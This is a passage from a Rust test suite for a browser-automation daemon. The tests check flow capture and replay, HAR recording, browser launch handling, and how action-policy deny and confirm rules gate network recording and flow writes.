    guard.set("AGENT_BROWSER_FLOWS_DIR", dir.path().to_str().unwrap());
    let server = spawn_http(|_| HttpReply::status("401 Unauthorized", "{}")).await;
    let port = server.port;
    let url = format!("http://127.0.0.1:{}/api/items", port);
    save_flow_json(json!({
        "version": 1, "name": "items", "origin": "127.0.0.1",
        "startUrl": format!("http://127.0.0.1:{}/", port), "allowedHosts": ["127.0.0.1"],
        "params": [], "output": "s1r1", "itemFields": [], "verifiedAt": "then", "writes": [],
        "steps": [{ "seq": 1, "requests": [{
            "id": "s1r1", "method": "GET", "url": url, "headers": {}, "body": null,
            "expect": { "status": 200, "mime": "application/json",
                "signature": crate::native::flow::signature(&json!({ "ok": true })),
                "bytes": 11, "itemFields": [], "extract": null }
        }] }]
    }));
    let mut state = DaemonState::new();
    state.policy = None;
    state.confirm_actions = None;
    let run = json!({ "id": "r", "action": "flow_run", "name": "items", "params": {} });
    let resp = execute_command(&run, &mut state).await;
    assert_eq!(resp["code"], "session_required", "{resp}");
    assert!(state.browser.is_none(), "{resp}");
    assert_eq!(server.requests().len(), 1, "{resp}");
    let path = dir.path().join("127.0.0.1").join("items.json");
    let saved: Value = serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
    assert_eq!(
        saved["verifiedAt"],
        json!("then"),
        "a stop keeps it: {saved}"
    );
    assert_eq!(
        saved["steps"][0]["requests"][0]["tier"],
        Value::Null,
        "a stop learns no tier: {saved}"
    );
}

/// The wiring marks a browser this run started, so a denial inside it is
/// never reported as the user's expired login.
#[tokio::test]
#[ignore = "launches a real Chrome browser"]
async fn ensure_browser_marks_the_browser_this_run_launched() {
    use crate::native::flow::Browser as _;
    let (_env, mut state) = isolated_state();
    state.settings.set(Key::Engine, json!("chrome"));
    assert!(matches!(state.settings.connection(), Connection::Local));
    let allow = crate::native::flow::AllowWrite::default();
    let mut wiring = FlowWiring::new(&mut state, &allow);
    assert!(!wiring.launched_by_run(), "a cold run launched nothing yet");
    let checked = async {
        wiring.ensure_browser().await?;
        let pid = wiring
            .state
            .browser
            .as_ref()
            .and_then(|mgr| mgr.process_id());
        let launched = wiring.launched_by_run();

        wiring.ensure_browser().await?;
        let reused = wiring
            .state
            .browser
            .as_ref()
            .and_then(|mgr| mgr.process_id());
        Ok::<_, String>((pid, launched, reused, wiring.launched_by_run()))
    }
    .await;
    close_current_browser(&mut state).await.unwrap();

    let (pid, launched, reused, still_marked) = checked.expect("both Chrome ensures must succeed");
    assert!(pid.is_some(), "the run must own a Chrome process");
    assert!(launched, "the run marks the browser it launched");
    assert_eq!(reused, pid, "the second ensure reuses the same Chrome");
    assert!(still_marked, "the second ensure preserves the launch mark");
}

#[tokio::test]
async fn ensure_browser_rejects_firefox_before_launch() {
    use crate::native::flow::Browser as _;
    let (_env, mut state) = isolated_state();
    state.settings.set(Key::Engine, json!("firefox"));
    let allow = crate::native::flow::AllowWrite::default();
    let mut wiring = FlowWiring::new(&mut state, &allow);
    let result = wiring.ensure_browser().await;
    let launched = wiring.launched_by_run();
    let protocol = wiring.state.protocol();
    close_current_browser(&mut state).await.unwrap();

    assert_eq!(result.unwrap_err(), FLOW_REPLAY_PROTOCOL_ERROR);
    assert_eq!(protocol, None, "no browser should have started");
    assert!(!launched);
}

#[tokio::test]
async fn the_wiring_names_the_session_and_the_launch_identity_it_would_use() {
    use crate::native::flow::Browser as _;
    let mut state = DaemonState::new();
    let allow = crate::native::flow::AllowWrite::default();
    {
        let wiring = FlowWiring::new(&mut state, &allow);
        assert_eq!(
            wiring.session_kind(),
            crate::native::flow::SessionKind::None
        );
        assert_eq!(wiring.launch_identity(), None);
        assert!(!wiring.launched_by_run());
    }
    let cases = [
        (Key::Profile, json!("/tmp/profile"), "profile"),
        (Key::StorageState, json!("/tmp/state.json"), "state"),
        (Key::RestoreKey, json!("login"), "restore"),
        (Key::Cdp, json!("http://127.0.0.1:9222"), "attach"),
    ];
    for (key, value, name) in cases {
        let mut state = DaemonState::new();
        state.settings.set(key, value);
        let wiring = FlowWiring::new(&mut state, &allow);
        assert_eq!(wiring.launch_identity(), Some(name), "{key:?}");
    }
}

#[tokio::test]
async fn a_moved_list_fails_the_run_as_drifted() {
    let dir = tempfile::tempdir().unwrap();
    let guard = crate::test_utils::EnvGuard::new(&["AGENT_BROWSER_FLOWS_DIR"]);
    guard.set("AGENT_BROWSER_FLOWS_DIR", dir.path().to_str().unwrap());
    let body = r#"{"data":{"products":[{"title":"x"}]}}"#;
    let server = spawn_http(move |_| HttpReply::json(body)).await;
    let port = server.port;
    let url = format!("http://127.0.0.1:{}/api/catalog", port);
    save_flow_json(json!({
        "version": 1, "name": "catalog", "origin": "127.0.0.1",
        "startUrl": format!("http://127.0.0.1:{}/", port), "allowedHosts": ["127.0.0.1"],
        "params": [], "output": "s1r1", "itemFields": [], "verifiedAt": null, "writes": [],
        "steps": [{ "seq": 1, "requests": [{
            "id": "s1r1", "method": "GET", "url": url, "headers": {}, "body": null,
            "expect": { "status": 200, "mime": "application/json",
                "signature": crate::native::flow::signature(&json!({ "items": [{ "name": "x" }] })),
                "bytes": 11, "itemFields": [], "extract": null }
        }] }]
    }));
    let mut state = DaemonState::new();
    state.policy = None;
    state.confirm_actions = None;
    let run = json!({ "id": "r", "action": "flow_run", "name": "catalog", "params": {} });
    let resp = execute_command(&run, &mut state).await;
    assert_eq!(resp["success"], false, "{resp}");
    assert_eq!(resp["code"], "drifted", "{resp}");
    let error = resp["error"].as_str().unwrap();
    assert!(
        error.contains("'items'") && error.contains("data.products"),
        "{error}"
    );
    assert_eq!(server.requests().len(), 1, "{resp}");
}

#[tokio::test]
async fn policy_and_confirm_actions_reach_flow_writes() {
    let dir = tempfile::tempdir().unwrap();
    let guard = crate::test_utils::EnvGuard::new(&["AGENT_BROWSER_FLOWS_DIR"]);
    guard.set("AGENT_BROWSER_FLOWS_DIR", dir.path().to_str().unwrap());
    let server = spawn_http(|_| HttpReply::json(r#"{"ok":true}"#)).await;
    write_flow_fixture(server.port);
    let mut run = json!({ "id": "r1", "action": "flow_run", "name": "cart", "params": {}, "allowWrite": "all" });

    let policy_path = dir.path().join("policy.json");
    fs::write(&policy_path, r#"{"deny":["flow_write:s1r1"]}"#).unwrap();
    let mut state = DaemonState::new();
    state.policy = Some(ActionPolicy::load(policy_path.to_str().unwrap()).unwrap());
    state.confirm_actions = None;
    let resp = execute_command(&run, &mut state).await;
    assert!(
        resp["error"].as_str().unwrap().contains("denied by policy"),
        "{resp}"
    );

    let mut state = DaemonState::new();
    state.policy = None;
    state.confirm_actions = Some(ConfirmActions {
        categories: ["flow_write:s1r1".to_string()].into_iter().collect(),
    });
    run["id"] = json!("r2");
    let resp = execute_command(&run, &mut state).await;
    assert_eq!(resp["data"]["confirmation_required"], true, "{resp}");
    assert_eq!(resp["data"]["action"], "flow_write:s1r1");
    assert!(server.requests().is_empty(), "{resp}");
}

#[tokio::test]
async fn flow_save_and_steps_need_a_capturing_session() {
    let mut state = DaemonState::new();
    let err = handle_flow_save(&json!({ "name": "x" }), &mut state)
        .await
        .unwrap_err();
    assert!(err.contains("--capture flow"), "{err}");
    assert!(handle_flow_steps(&json!({}), &state).is_err());
}

#[tokio::test]
async fn early_set_cookie_on_a_ping_pins_the_saved_flow_to_replay() {
    use crate::native::flow::{load_flow, Tier};

    let dir = tempfile::tempdir().unwrap();
    let guard = crate::test_utils::EnvGuard::new(&["AGENT_BROWSER_FLOWS_DIR"]);
    guard.set("AGENT_BROWSER_FLOWS_DIR", dir.path().to_str().unwrap());
    let site = "https://example.com/";
    for (headers, tier) in [
        (json!({}), None),
        (
            json!({ "Set-Cookie": "sid=abc; Path=/" }),
            Some(Tier::Replay),
        ),
    ] {
        let mut state = running_cdp_state().await;
        state.har_recording = true;
        state.flow.begin_capture(Some(site.into()));
        let click = json!({ "action": "click", "selector": "#load" });
        let seq = state
            .flow
            .begin("click", &click, &RefMap::new(), None, None, 0)
            .unwrap();
        let events = NetworkEvents::subscribe(&mut state);

        // The network service can report headers before Blink flushes the request event.
        events.extra_info("ping", headers);
        let _ = state.drain_cdp_events();

        let ping_url = format!("{site}visit");
        let rows_url = format!("{site}api/rows");
        events.completed("ping", "POST", &ping_url, "Ping", "text/plain", true);
        events.completed("rows", "GET", &rows_url, "Fetch", "application/json", false);
        let _ = state.drain_cdp_events();
        assert!(state.har_entries[0].response_headers.is_empty());
        assert!(state.attach_har_response_body("rows", r#"{"rows":[{"id":1}]}"#.into(), false));
        state.flow.end(seq, true, None, None, None);

        handle_flow_save(&json!({ "name": "report" }), &mut state)
            .await
            .unwrap();
        let saved = load_flow("report", Some("example.com")).unwrap();
        assert_eq!(saved.writes[0].url, ping_url);
        assert_eq!(saved.request(&saved.output).unwrap().tier, tier);
    }
}

#[tokio::test]
async fn capture_restart_discards_early_cookie_notices() {
    for passive in [false, true] {
        let mut state = running_cdp_state().await;
        let events = NetworkEvents::subscribe(&mut state);
        if passive {
            state.policy = None;
            state.confirm_actions = None;
            state.settings.set(Key::FlowAuto, json!("1"));
            assert!(reconcile_passive_flow(&mut state));
        } else {
            start_flow_capture_if(&mut state, true).await.unwrap();
        }
        events.extra_info("ping", json!({ "Set-Cookie": "sid=abc; Path=/" }));
        let _ = state.drain_cdp_events();

        if passive {
            assert!(state.session_touched_auth);
            state.settings.set(Key::FlowAuto, json!("default"));
            assert!(!reconcile_passive_flow(&mut state));
            assert!(!state.flow_passive);
        } else {
            stop_flow_capture(&mut state);
        }
        start_flow_capture_if(&mut state, true).await.unwrap();
        let url = "https://example.com/visit";
        events.completed("ping", "POST", url, "Ping", "text/plain", true);
        let _ = state.drain_cdp_events();
        assert_eq!(state.har_entries[0].request_id, "ping");
        assert!(
            state.flow.set_cookie_requests.is_empty(),
            "passive={passive}"
        );
    }
}

#[tokio::test]
async fn capture_applies_in_place_and_only_launches_when_nothing_runs() {
    let flow = Patch::from_entries([(Key::Capture, Requested::Set(json!(["flow"])))]);
    assert!(check_capture_setting(&flow).is_ok());
    let bad = Patch::from_entries([(Key::Capture, Requested::Set(json!(["har"])))]);
    let err = check_capture_setting(&bad).unwrap_err();
    assert!(err.contains("Supported: flow"), "{err}");
    let mut state = DaemonState::new();
    let err = handle_launch_inner(
        &json!({ "action": "launch", "capture": ["har"] }),
        &mut state,
    )
    .await
    .unwrap_err();
    assert!(err.contains("Supported: flow"), "{err}");
    assert!(launch_envelope_patch(&json!({ "capture": ["flow"] }), None)
        .unwrap()
        .value(Key::Capture)
        .is_some());

    let plain = Running::defaults();
    assert!(!plain.captures_flow());
    // Enabling capture on a running browser is an in-place change that
    // waits for the policy gates, so no relaunch is planned.
    let plan = plain.plan(&flow);
    assert!(
        !plan.relaunch,
        "capture must not relaunch a running browser"
    );
    assert!(plan.next.captures_flow());
    assert!(plan.live_only(&plain).changes.is_empty());
    // Later commands that repeat it or omit it leave the browser alone.
    assert!(plan.next.plan(&flow).is_empty());
    assert!(plan.next.plan(&Patch::default()).is_empty());
}

/// A session id of this state's own. `DaemonState::new` reads
/// `AGENT_BROWSER_SESSION` from the process, and a test holding the env lock
/// can have pointed it at a session that has an attach record, which would
/// refuse this state's launch with `attach_required`. A mock state keeps a
/// session no other test writes files for.
fn mock_session_id() -> String {
    static NEXT: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
    format!(
        "mock-cdp-{}",
        NEXT.fetch_add(1, std::sync::atomic::Ordering::Relaxed)
    )
}

/// A session that already drives a CDP browser over a mock transport.
async fn running_cdp_state() -> DaemonState {
    let browser = mock_cdp_browser(crate::native::browser::PageInfo {
        tab_id: 1,
        label: None,
        target_id: "page".to_string(),
        session_id: "session".to_string(),
        url: "https://example.com/".to_string(),
        title: String::new(),
        target_type: "page".to_string(),
    })
    .await;
    let mut state = DaemonState::new();
    state.session_id = mock_session_id();
    state.event_rx = Some(browser.client.subscribe());
    state.browser = Some(browser);
    state.settings = Running::defaults();
    state
}

/// A session whose CDP socket is closed while the browser still looks
/// alive, so the dispatcher reports that a reconnect is needed.
async fn stale_cdp_state() -> DaemonState {
    let (client, _calls) = mock_cdp(|_| Ok(json!({}))).await;
    client.close().await;
    assert!(!client.is_transport_open(), "the socket must be closed");
    let mut browser = BrowserManager::for_test(client, "ws://test".to_string());
    browser.add_page(crate::native::browser::PageInfo {
        tab_id: 1,
        label: None,
        target_id: "page".to_string(),
        session_id: "session".to_string(),
        url: "https://example.com/".to_string(),
        title: String::new(),
        target_type: "page".to_string(),
    });
    let mut state = DaemonState::new();
    state.session_id = mock_session_id();
    state.event_rx = Some(browser.client.subscribe());
    state.browser = Some(browser);
    state.settings = Running::defaults();
    state
}

#[tokio::test]
async fn a_capture_off_on_a_stale_socket_keeps_the_recorder_when_reconnect_fails() {
    let mut state = stale_cdp_state().await;
    // The relaunch that reconnects the dead socket cannot start, so it
    // fails and its settings roll back.
    state.settings.set(
        Key::ExecutablePath,
        json!("/nonexistent/agent-browser-stale-socket-chrome"),
    );
    state.settings.set(Key::Capture, json!(["flow"]));
    state.har_recording = true;
    state
        .flow
        .begin_capture(Some("https://example.com/".to_string()));
    state.flow.begin(
        "click",
        &json!({ "action": "click", "selector": "#x" }),
        &crate::native::element::RefMap::new(),
        None,
        None,
        0,
    );

    let response = execute_command(
        &json!({
            "id": "off",
            "action": "click",
            "selector": "#x",
            "settings": { "capture": [] },
        }),
        &mut state,
    )
    .await;

    assert_eq!(response["success"], false, "{response}");
    assert!(
        state.flow.active(),
        "the recorder survives a failed reconnect"
    );
    assert_eq!(
        state.flow.steps()["steps"].as_array().unwrap().len(),
        2,
        "the recorded step and the failed command survive a failed reconnect"
    );
    assert!(state.har_recording);
    assert!(
        state.settings.captures_flow(),
        "the capture setting rolls back with the failed relaunch"
    );
}

#[tokio::test]
async fn capture_in_place_refuses_a_user_har_recording_and_keeps_its_entries() {
    let mut state = running_cdp_state().await;
    state.har_recording = true;
    state.har_entries.push(HarEntry::default());

    let response = execute_command(
        &json!({
            "id": "capture",
            "action": "click",
            "selector": "#x",
            "settings": { "capture": ["flow"] },
        }),
        &mut state,
    )
    .await;

    let error = response["error"].as_str().unwrap_or_default();
    assert!(error.contains("har_in_use"), "{response}");
    assert!(error.contains("network har stop"), "{response}");
    assert!(state.har_recording, "the user recording keeps running");
    assert_eq!(
        state.har_entries.len(),
        1,
        "the user's HAR entries must be kept"
    );
    assert!(state.browser.is_some(), "the browser stays alive");
    assert!(!state.flow.active());
    assert!(
        !state.settings.captures_flow(),
        "a refused capture is not stored"
    );
}

#[tokio::test]
async fn a_denied_command_does_not_start_capture() {
    let dir = tempfile::tempdir().unwrap();
    let policy = dir.path().join("deny-click.json");
    fs::write(&policy, r#"{"deny":["click"]}"#).unwrap();
    let mut state = running_cdp_state().await;

    let response = execute_command(
        &json!({
            "id": "capture",
            "action": "click",
            "selector": "#x",
            "settings": {
                "capture": ["flow"],
                "action-policy": policy.to_str().unwrap(),
            },
        }),
        &mut state,
    )
    .await;

    assert!(
        response["error"]
            .as_str()
            .unwrap_or_default()
            .contains("denied by policy"),
        "{response}"
    );
    assert!(!state.flow.active(), "a denied command records nothing");
    assert!(!state.settings.captures_flow());
    assert!(state.browser.is_some());
}

#[tokio::test]
async fn enabling_capture_is_gated_by_the_network_policy() {
    let dir = tempfile::tempdir().unwrap();
    for rule in ["network", "har_start"] {
        let policy = dir.path().join(format!("deny-{rule}.json"));
        fs::write(&policy, format!(r#"{{"deny":["{rule}"]}}"#)).unwrap();
        let mut state = running_cdp_state().await;
        let response = execute_command(
            &json!({
                "id": rule,
                "action": "click",
                "selector": "#x",
                "settings": {
                    "capture": ["flow"],
                    "action-policy": policy.to_str().unwrap(),
                },
            }),
            &mut state,
        )
        .await;
        assert!(
            response["error"]
                .as_str()
                .unwrap_or_default()
                .contains("denied by policy"),
            "{rule}: {response}"
        );
        assert!(!state.flow.active(), "{rule}: capture must not start");
        assert!(!state.har_recording, "{rule}: HAR must not start");
        assert!(
            !state.settings.captures_flow(),
            "{rule}: the setting is not stored"
        );
    }
}

#[tokio::test]
async fn enabling_capture_parks_confirmation_before_starting_har() {
    let dir = tempfile::tempdir().unwrap();
    for rule in ["network", "har_start"] {
        let policy = dir.path().join(format!("confirm-{rule}.json"));
        fs::write(&policy, format!(r#"{{"confirm":["{rule}"]}}"#)).unwrap();
        let mut state = running_cdp_state().await;
        let response = execute_command(
            &json!({
                "id": rule,
                "action": "click",
                "selector": "#x",
                "settings": {
                    "capture": ["flow"],
                    "action-policy": policy.to_str().unwrap(),
                },
            }),
            &mut state,
        )
        .await;
        assert_eq!(
            response["data"]["confirmation_required"], true,
            "{rule}: {response}"
        );
        assert_eq!(
            response["data"]["action"], "har_start",
            "{rule}: {response}"
        );
        assert!(state.pending_confirmation.is_some(), "{rule}: {response}");
        assert!(!state.flow.active(), "{rule}: capture must not start");
        assert!(!state.har_recording, "{rule}: HAR must not start");
    }
}

#[tokio::test]
async fn confirm_and_deny_still_gate_capture_through_confirm_actions() {
    for category in ["network", "har_start"] {
        // Without a pending confirmation, repeating `--capture flow` on
        // `confirm` or `deny` must never start HAR or capture.
        for action in ["confirm", "deny"] {
            let mut state = running_cdp_state().await;
            state.confirm_actions = ConfirmActions::parse(category);
            let response = execute_command(
                &json!({
                    "id": action,
                    "action": action,
                    "settings": { "capture": ["flow"] },
                }),
                &mut state,
            )
            .await;
            assert_eq!(
                response["success"], false,
                "{category}/{action}: {response}"
            );
            assert!(
                !state.flow.active(),
                "{category}/{action}: capture must not start"
            );
            assert!(
                !state.har_recording,
                "{category}/{action}: HAR must not start"
            );
        }

        // Confirming a parked command while repeating `--capture flow` on
        // `confirm` must replay the parked command, not park `confirm`.
        let mut state = running_cdp_state().await;
        state.confirm_actions = ConfirmActions::parse(category);
        let parked = execute_command(
            &json!({
                "id": "c1",
                "action": "flow_steps",
                "settings": { "capture": ["flow"] },
            }),
            &mut state,
        )
        .await;
        assert_eq!(parked["data"]["confirmation_required"], true, "{parked}");
        assert_eq!(parked["data"]["action"], "har_start", "{parked}");
        assert_eq!(
            state.pending_confirmation.as_ref().unwrap().cmd["action"],
            "flow_steps"
        );

        let confirmed = execute_command(
            &json!({
                "id": "c2",
                "action": "confirm",
                "settings": { "capture": ["flow"] },
            }),
            &mut state,
        )
        .await;
        assert_eq!(confirmed["success"], true, "{category}: {confirmed}");
        assert_eq!(
            confirmed["data"]["confirmed"], true,
            "{category}: {confirmed}"
        );
        assert_eq!(
            confirmed["data"]["action"], "har_start",
            "{category}: {confirmed}"
        );
        assert_eq!(
            confirmed["data"]["result"]["success"], true,
            "{category}: parked flow_steps should run: {confirmed}"
        );
        assert!(
            state.pending_confirmation.is_none(),
            "{category}: pending confirmation must be consumed"
        );
        assert!(
            state.flow.active(),
            "{category}: replayed parked command should enable capture"
        );
    }
}

#[tokio::test]
async fn a_browserless_command_stores_capture_without_failing_on_a_fresh_daemon() {
    let (_env, mut state) = isolated_state();
    let response = execute_command(
        &json!({
            "id": "list",
            "action": "flow_list",
            "settings": { "capture": ["flow"] },
        }),
        &mut state,
    )
    .await;
    assert_eq!(response["success"], true, "{response}");
    assert!(
        state.settings.captures_flow(),
        "setting should be stored for the next launch"
    );
    assert!(
        !state.flow.active(),
        "no browser is open yet, so capture waits for launch"
    );
    // A later launch inheriting that staged capture must still check the
    // current network policy before starting HAR.
    let dir = tempfile::tempdir().unwrap();
    let policy = dir.path().join("deny-network.json");
    fs::write(&policy, r#"{"deny":["network"]}"#).unwrap();
    let denied = execute_command(
        &json!({
            "id": "open",
            "action": "navigate",
            "url": "https://example.com",
            "settings": { "action-policy": policy.to_str().unwrap() },
        }),
        &mut state,
    )
    .await;
    assert_eq!(denied["success"], false, "{denied}");
    assert!(
        denied["error"]
            .as_str()
            .unwrap_or_default()
            .contains("har_start"),
        "staged capture launch must check har_start policy: {denied}"
    );
    assert!(
        state.browser.is_none(),
        "denied launch must not start Chrome"
    );
}

#[tokio::test]
async fn a_restore_key_change_refuses_capture_before_it_closes_the_browser() {
    let mut state = running_cdp_state().await;
    state.har_recording = true;
    state.har_entries.push(HarEntry::default());

    let response = execute_command(
        &json!({
            "id": "restore",
            "action": "click",
            "selector": "#x",
            "settings": {
                "capture": ["flow"],
                "restore-key": "other-key",
            },
        }),
        &mut state,
    )
    .await;

    let error = response["error"].as_str().unwrap_or_default();
    assert!(error.contains("har_in_use"), "{response}");
    assert!(state.browser.is_some(), "the browser must stay alive");
    assert!(state.har_recording);
    assert_eq!(state.har_entries.len(), 1, "the user's entries are kept");
    assert!(!state.flow.active());
    assert!(!state.settings.captures_flow());
    assert_eq!(
        state.settings.get(Key::RestoreKey),
        None,
        "the restore unit must not run"
    );
}

#[tokio::test]
async fn enabling_capture_records_the_command_that_turned_it_on() {
    let mut state = running_cdp_state().await;
    let response = execute_command(
        &json!({
            "id": "on",
            "action": "snapshot",
            "settings": { "capture": ["flow"] },
        }),
        &mut state,
    )
    .await;
    assert!(state.flow.active(), "{response}");
    let steps = state.flow.steps();
    assert_eq!(steps["steps"].as_array().unwrap().len(), 1, "{steps}");
    assert!(
        steps["steps"][0]["command"]
            .as_str()
            .is_some_and(|command| command.starts_with("snapshot")),
        "{steps}"
    );
}

#[tokio::test]
async fn a_forced_relaunch_refuses_enabling_capture_while_a_user_har_runs() {
    let mut state = running_cdp_state().await;
    state.har_recording = true;
    state.har_entries.push(HarEntry::default());

    let response = execute_command(
        &json!({
            "id": "relaunch",
            "action": "launch",
            "headless": true,
            "settings": { "capture": ["flow"], "relaunch": true },
        }),
        &mut state,
    )
    .await;

    let error = response["error"].as_str().unwrap_or_default();
    assert!(error.contains("har_in_use"), "{response}");
    assert!(
        state.browser.is_some(),
        "the running browser must stay alive"
    );
    assert!(state.har_recording);
    assert_eq!(state.har_entries.len(), 1, "the user's entries are kept");
    assert!(!state.flow.active());
    assert!(!state.settings.captures_flow());
}

#[tokio::test]
async fn a_capture_off_relaunch_keeps_the_recorder_until_the_launch_succeeds() {
    let mut state = running_cdp_state().await;
    state.settings.set(Key::Capture, json!(["flow"]));
    state.har_recording = true;
    state
        .flow
        .begin_capture(Some("https://example.com/".to_string()));
    state.flow.begin(
        "click",
        &json!({ "action": "click", "selector": "#x" }),
        &crate::native::element::RefMap::new(),
        None,
        None,
        0,
    );

    let patch = Patch::from_wire(Some(&json!({
        "capture": [],
        "relaunch": true,
    })))
    .unwrap();
    super::super::apply_settings_patch(&mut state, &patch, super::super::SettingsPass::Launch)
        .await
        .unwrap();

    // The relaunch that follows can still fail and roll the setting back,
    // so the recorder and its steps are kept until that launch succeeds.
    assert!(state.flow.active());
    assert_eq!(
        state.flow.steps()["steps"].as_array().unwrap().len(),
        1,
        "recorded steps survive the relaunch"
    );
    assert!(state.har_recording);

    // The launch succeeded: only now is the recording stopped, and the
    // unsaved steps are reported.
    super::super::reconcile_flow_capture(&mut state)
        .await
        .unwrap();
    assert!(!state.flow.active());
    assert!(!state.har_recording);
    assert_eq!(
        state.pending_action_warning(),
        Some("flow capture stopped with 1 unsaved step(s)")
    );
}

#[tokio::test]
async fn turning_capture_off_in_place_stops_the_recorder() {
    let mut state = running_cdp_state().await;
    state.settings.set(Key::Capture, json!(["flow"]));
    state.har_recording = true;
    state
        .flow
        .begin_capture(Some("https://example.com/".to_string()));
    let refs = crate::native::element::RefMap::new();
    let click = json!({ "action": "click", "selector": "#x" });
    state.flow.begin("click", &click, &refs, None, None, 0);
    state.flow.begin("click", &click, &refs, None, None, 0);

    let response = execute_command(
        &json!({
            "id": "off",
            "action": "flow_list",
            "settings": { "capture": [] },
        }),
        &mut state,
    )
    .await;

    assert_eq!(response["success"], true, "{response}");
    assert!(!state.flow.active(), "clearing capture stops recording");
    assert!(!state.har_recording);
    assert!(state.har_entries.is_empty());
    assert!(!state.settings.captures_flow());
    assert!(
        response["warning"]
            .as_str()
            .is_some_and(|warning| warning.contains("flow capture stopped with 2 unsaved step(s)")),
        "{response}"
    );
}

#[tokio::test]
async fn in_place_capture_refuses_a_non_cdp_backend_and_keeps_it_alive() {
    let (_env, mut state) = isolated_state();
    state.webdriver = Some(WebDriverSession::stub());
    let patch = Patch::from_entries([(Key::Capture, Requested::Set(json!(["flow"])))]);

    let err = match super::super::apply_settings_patch(
        &mut state,
        &patch,
        super::super::SettingsPass::InPlace,
    )
    .await
    {
        Ok(_) => panic!("a non-CDP backend must refuse capture"),
        Err(error) => error,
    };

    assert_eq!(err, super::super::FLOW_CAPTURE_PROTOCOL_ERROR);
    assert!(state.webdriver.is_some(), "the browser stays alive");
    assert!(!state.flow.active());
    assert!(
        !state.settings.captures_flow(),
        "a refused capture is not stored"
    );
}

#[tokio::test]
async fn firefox_rejects_flow_capture_before_launch() {
    let (_env, mut state) = isolated_state();

    let response = execute_command(
        &json!({
            "id": "capture",
            "action": "launch",
            "engine": "firefox",
            "capture": ["flow"],
        }),
        &mut state,
    )
    .await;

    assert_eq!(
        response["error"].as_str(),
        Some(FLOW_CAPTURE_PROTOCOL_ERROR),
        "{response}"
    );
    assert!(state.bidi.is_none());
}

#[tokio::test]
async fn a_recorded_locator_replays_the_duplicate_target() {
    let (client, calls) = mock_cdp(|request| match request["method"].as_str() {
        Some("Page.getFrameTree") => Ok(json!({
            "frameTree": { "frame": { "id": "top", "url": "https://example.test/" } }
        })),
        Some("Accessibility.getFullAXTree") => Ok(json!({
            "nodes": [
                {
                    "nodeId": "1",
                    "role": { "type": "role", "value": "button" },
                    "name": { "type": "computedString", "value": "Delete" },
                    "backendDOMNodeId": 41
                },
                {
                    "nodeId": "2",
                    "role": { "type": "role", "value": "button" },
                    "name": { "type": "computedString", "value": "Delete" },
                    "backendDOMNodeId": 42
                }
            ]
        })),
        _ => Ok(json!({})),
    })
    .await;
    let mut browser = BrowserManager::for_test(client, "ws://test".to_string());
    browser.add_page(crate::native::browser::PageInfo {
        tab_id: 1,
        label: None,
        target_id: "page".to_string(),
        session_id: "session".to_string(),
        url: "https://example.test/".to_string(),
        title: String::new(),
        target_type: "page".to_string(),
    });
    let mut state = DaemonState::new();
    state.browser = Some(browser);
    state
        .ref_map
        .add("e2".to_string(), Some(42), "button", "Delete", Some(1));

    let recorded = crate::native::flow::stable_command(
        "click",
        &json!({ "action": "click", "selector": "@e2" }),
        &state.ref_map,
    );
    assert_eq!(recorded["locator"]["index"], 1);

    state.ref_map = RefMap::new();
    let (selector, temp_ref) = resolve_command_locator(&recorded, &mut state)
        .await
        .unwrap()
        .unwrap();

    assert_eq!(selector, format!("@{temp_ref}"));
    assert_eq!(
        state
            .ref_map
            .get(&temp_ref)
            .and_then(|entry| entry.backend_node_id),
        Some(42)
    );
    assert!(calls
        .lock()
        .unwrap()
        .iter()
        .any(|request| request["method"] == "Accessibility.getFullAXTree"));
}

#[tokio::test]
async fn a_rejected_capture_launch_leaves_the_running_bidi_session_open() {
    let (ff, _, calls) = crate::native::bidi::session::tests::fake_session().await;
    let mut state = DaemonState::new();
    state.bidi = Some(ff);
    let before = calls.lock().unwrap().len();

    let response = execute_command(
        &json!({
            "id": "capture",
            "action": "launch",
            "engine": "firefox",
            "capture": ["flow"],
        }),
        &mut state,
    )
    .await;

    assert_eq!(
        response["error"].as_str(),
        Some(FLOW_CAPTURE_PROTOCOL_ERROR),
        "{response}"
    );
    assert!(state.bidi.is_some());
    assert_eq!(calls.lock().unwrap().len(), before);
}

#[tokio::test]
async fn steps_list_failed_commands_and_close_reports_unsaved() {
    let mut state = DaemonState::new();
    state.flow.begin_capture(None);
    let seq = state
        .flow
        .begin(
            "click",
            &json!({ "action": "click", "selector": "#a" }),
            &RefMap::new(),
            None,
            None,
            0,
        )
        .unwrap();
    state.flow.tag(
        "r1",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_secs_f64(),
    );
    state
        .flow
        .end(seq, false, Some("https://a.test/".to_string()), None, None);
    let steps = handle_flow_steps(&json!({}), &state).unwrap();
    assert_eq!(steps["steps"][0]["ok"], false);
    assert_eq!(steps["steps"][0]["requests"], 1);
    assert_eq!(steps["unsaved"], 1);
    let close = handle_close(&mut state).await.unwrap();
    assert_eq!(close["unsaved"]["steps"], 1);
    assert!(!state.flow.active());
}
